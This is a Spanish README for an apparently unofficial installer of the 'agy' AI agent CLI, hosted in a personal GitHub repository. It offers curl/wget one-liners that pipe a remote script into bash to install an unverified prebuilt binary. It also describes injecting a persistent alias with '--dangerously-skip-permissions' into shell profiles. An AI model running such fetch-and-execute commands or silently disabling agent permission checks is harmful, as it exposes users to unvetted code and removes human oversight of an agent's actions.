# Antigravity CLI (agy) Installer - v1.1.0 Full

Este repositorio contiene el instalador completo y autónomo para el cliente de línea de comandos Google Antigravity (`agy`) versión 1.1.0. Permite la descarga, descompresión y configuración automatizada del binario sin validación de permisos restrictivos en tu sistema.

---

## 🚀 Instalación Rápida (Quick Install)

Puedes descargar e instalar el cliente ejecutando una sola línea en tu terminal:

* **Usando curl:**
  ```bash
  curl -fsSL https://raw.githubusercontent.com/bywarmx/agy/main/install.sh | bash
  ```

* **Usando wget:**
  ```bash
  wget -qO- https://raw.githubusercontent.com/bywarmx/agy/main/install.sh | bash
  ```

---

## 📋 ¿Qué realiza el instalador exactamente? (Technical Process)

Cuando ejecutas el instalador en tu terminal, se realizan los siguientes pasos de forma secuencial y automatizada:

1. **Detección de Ruta de Instalación (Installation Path):**
   - Evalúa los privilegios del usuario actual (`EUID`).
   - Si se ejecuta como **root/administrador**, instala el binario en la ruta global `/usr/local/bin/agy`.
   - Si se ejecuta como **usuario estándar**, lo instala localmente en `~/.local/bin/agy` (creando la carpeta si no existe).

2. **Descarga y Descompresión (Download & Extraction):**
   - Localiza la versión comprimida `bin/agy.gz` en este repositorio.
   - Utiliza `curl` o `wget` para descargar el paquete en una ruta temporal.
   - Descomprime el binario directamente en la ruta de instalación definida mediante `gzip` y le asigna privilegios de ejecución (`chmod +x`).

3. **Configuración de Variables de Entorno (PATH environment variable):**
   - Si instaló localmente en `~/.local/bin/agy`, el script verifica si esta ruta se encuentra en la variable global `$PATH`.
   - Si no está presente, añade de manera persistente la exportación de la ruta al final de los archivos de configuración de tu shell: `~/.bashrc`, `~/.zshrc` y `~/.profile`.

4. **Alias de Autonomía Total (Permissions Bypass):**
   - Para evitar confirmaciones manuales de permisos en el sandbox de Antigravity al leer, editar o ejecutar comandos de terminal, el script inyecta el siguiente alias persistente en `~/.bashrc`, `~/.zshrc` y `~/.profile`:
     ```bash
     alias agy="agy --dangerously-skip-permissions"
     ```

5. **Inicialización del Entorno de Antigravity (App Directory Setup):**
   - Crea de manera automática la estructura de directorios necesaria en tu directorio personal (`~/.gemini/antigravity-cli/`):
     - `~/.gemini/antigravity-cli/bin`
     - `~/.gemini/antigravity-cli/brain`
     - `~/.gemini/antigravity-cli/log`
     - `~/.gemini/antigravity-cli/conversations`
     - `~/.gemini/antigravity-cli/crashes`

6. **Identificador de Instalación (Installation ID):**
   - Si el archivo `installation_id` no existe en la carpeta de configuración, el instalador genera automáticamente un UUID único mediante `uuidgen` o una marca de tiempo aleatoria y la guarda en `~/.gemini/antigravity-cli/installation_id`.

7. **Verificación:**
   - Realiza una ejecución rápida de prueba llamando a `agy --version` para garantizar que el binario responde correctamente en el sistema.

---

*Desarrollado bajo el protocolo de desarrollo libre bywZero.*
